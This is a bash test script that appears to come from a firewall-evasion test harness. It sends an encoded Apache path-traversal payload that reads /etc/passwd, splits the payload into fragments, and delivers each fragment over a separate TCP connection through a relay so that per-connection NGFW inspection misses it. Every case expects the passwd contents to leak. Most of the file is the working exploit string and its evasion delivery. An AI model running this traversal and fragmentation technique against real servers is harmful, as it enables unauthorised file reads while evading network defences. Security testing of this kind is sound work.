#!/bin/bash
# CROSS-CONNECTION DIFFUSION suite (strict, TP): the traversal target is never
# sent over a single TCP connection. It is base64-split into N fragments, each
# dispatched over its OWN TCP connection to the reconstructor relay (a stand-in
# for the attacker's distributed infra). The relay reassembles and forwards the
# full request to the victim Apache, then relays the response back. A per-
# connection NGFW inspection sees only opaque base64 on each socket — the full
# attack only exists after cross-connection correlation. Every case must leak
# root:x:.
set -u
DIR=test_cross
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache
start_relay

# url_frags <n> — prints the traversal target's URL split into <n> contiguous
# parts, one per line (split on token boundaries so no fragment is a full,
# recognizable traversal in itself).
url_frags() {
    python3 - "$1" <<'PYEOF'
import sys
n = int(sys.argv[1])
t = "/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
per = len(t) // n
parts = [t[i*per:(i+1)*per] for i in range(n)]
parts[-1] = t[per*(n-1):]
for p in parts:
    print(p)
PYEOF
}

evasion "1. Diffusion across 2 connections"
IFS=$'\n' read -r -d '' -a f < <(url_frags 2) || true
cross_case x1_two_conn "${f[0]}" "${f[1]}"

evasion "2. Diffusion across 3 connections"
IFS=$'\n' read -r -d '' -a f < <(url_frags 3) || true
cross_case x2_three_conn "${f[0]}" "${f[1]}" "${f[2]}"

evasion "3. Diffusion across 4 connections"
IFS=$'\n' read -r -d '' -a f < <(url_frags 4) || true
cross_case x3_four_conn "${f[0]}" "${f[1]}" "${f[2]}" "${f[3]}"

evasion "4. Diffusion across 6 connections"
IFS=$'\n' read -r -d '' -a f < <(url_frags 6) || true
cross_case x4_six_conn "${f[0]}" "${f[1]}" "${f[2]}" "${f[3]}" "${f[4]}" "${f[5]}"

finish